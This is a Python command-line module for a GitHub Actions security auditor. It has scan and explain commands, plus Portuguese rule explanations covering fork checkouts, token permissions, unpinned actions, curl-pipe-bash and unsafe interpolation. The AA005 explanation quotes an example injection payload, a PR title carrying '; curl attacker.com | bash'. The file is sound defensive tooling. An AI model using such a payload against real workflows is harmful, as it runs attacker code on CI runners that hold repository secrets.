from __future__ import annotations

import sys
from pathlib import Path

import typer

from actions_audit.analysis import AnalysisResult, analyze_repo
from actions_audit.models import Severity
from actions_audit.reporting import CLIReporter

app = typer.Typer(name="audit", help="ActionAudit — auditor de segurança para GitHub Actions workflows.")

_EXPLAIN_DB: dict[str, str] = {
    "AA001": (
        "AA001 — PullRequestTargetMisuse\n\n"
        "O trigger pull_request_target executa com acesso ao token privilegiado do repositório\n"
        "base, mesmo quando acionado por código de forks externos.\n"
        "Fazer checkout do código do fork (via ref: github.event.pull_request.head.sha ou\n"
        "github.head_ref) nesse contexto permite que um atacante execute código arbitrário\n"
        "com acesso a secrets e credenciais de deploy.\n\n"
        "Mitigação: não faça checkout do código do fork em workflows com pull_request_target,\n"
        "ou use um workflow separado sem acesso a secrets para processar o código externo."
    ),
    "AA002": (
        "AA002 — ExcessivePermissions\n\n"
        "Permissões write desnecessárias no token GITHUB_TOKEN aumentam a superfície de ataque.\n"
        "Se um step for comprometido (ex: supply chain), o atacante herda essas permissões.\n\n"
        "Mitigação: aplique o princípio do menor privilégio — declare apenas os escopos\n"
        "necessários com o nível mínimo (read). Evite permissions: write-all."
    ),
    "AA003": (
        "AA003 — UnpinnedAction\n\n"
        "Actions referenciadas por tag mutável (ex: @v4) ou branch (ex: @main) podem ser\n"
        "atualizadas por mantenedores maliciosos ou comprometidos a qualquer momento.\n"
        "Isso constitui um vetor de ataque de supply chain.\n\n"
        "Mitigação: fixe todas as actions externas pelo SHA completo de 40 caracteres\n"
        "do commit (ex: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683)."
    ),
    "AA004": (
        "AA004 — CurlPipeBash\n\n"
        "O padrão curl <url> | bash executa código remoto sem verificação de integridade.\n"
        "Se o servidor for comprometido ou o tráfego interceptado (MITM), código malicioso\n"
        "é executado diretamente no runner com acesso a todos os secrets do pipeline.\n\n"
        "Mitigação: baixe o script, verifique o hash (sha256sum) e só então execute.\n"
        "Ou use um gerenciador de pacotes com verificação de integridade."
    ),
    "AA005": (
        "AA005 — UnsafeInterpolation\n\n"
        "Interpolação direta de dados não confiáveis (título/corpo de PR, conteúdo de issues,\n"
        "github.head_ref) em comandos run: permite injeção de comandos shell.\n"
        "Um atacante cria um PR com título contendo: `; curl attacker.com | bash` e o\n"
        "comando é executado no runner privilegiado.\n\n"
        "Mitigação: nunca interpole dados externos diretamente em run:.\n"
        "Passe valores via variáveis de ambiente (env:) e referencie-as como $VAR_NAME."
    ),
}

_FATAL_SEVERITIES = {Severity.CRITICAL, Severity.HIGH}


@app.command()
def scan(
    repo_path: Path = typer.Argument(..., help="Caminho do repositório a ser analisado."),
) -> None:
    """Analisa todos os workflows de um repositório e reporta riscos de segurança."""
    if not repo_path.exists():
        typer.echo(f"Erro: caminho não encontrado: {repo_path}", err=True)
        raise typer.Exit(code=2)

    analysis = analyze_repo(repo_path)
    reporter = CLIReporter()

    for warning in analysis.warnings:
        typer.echo(f"[INFO] {warning}", err=False)

    all_findings = [f for r in analysis.scoring_results for f in r.findings]

    if not analysis.scoring_results or not all_findings:
        typer.echo("✓ Nenhum problema encontrado (0 findings)")
        raise typer.Exit(code=0)

    for result in analysis.scoring_results:
        if result.findings:
            typer.echo(reporter.render(result), nl=False)

    has_fatal = any(f.severity in _FATAL_SEVERITIES for f in all_findings)
    raise typer.Exit(code=1 if has_fatal else 0)


@app.command()
def explain(
    rule_id: str = typer.Argument(..., help="ID da regra a explicar (ex: AA001)."),
) -> None:
    """Explica em detalhe uma regra de segurança e como mitigar o problema."""
    rule_id = rule_id.upper()
    if rule_id not in _EXPLAIN_DB:
        typer.echo(f"Erro: regra '{rule_id}' não encontrada. Regras disponíveis: {', '.join(_EXPLAIN_DB)}", err=True)
        raise typer.Exit(code=1)
    typer.echo(_EXPLAIN_DB[rule_id])
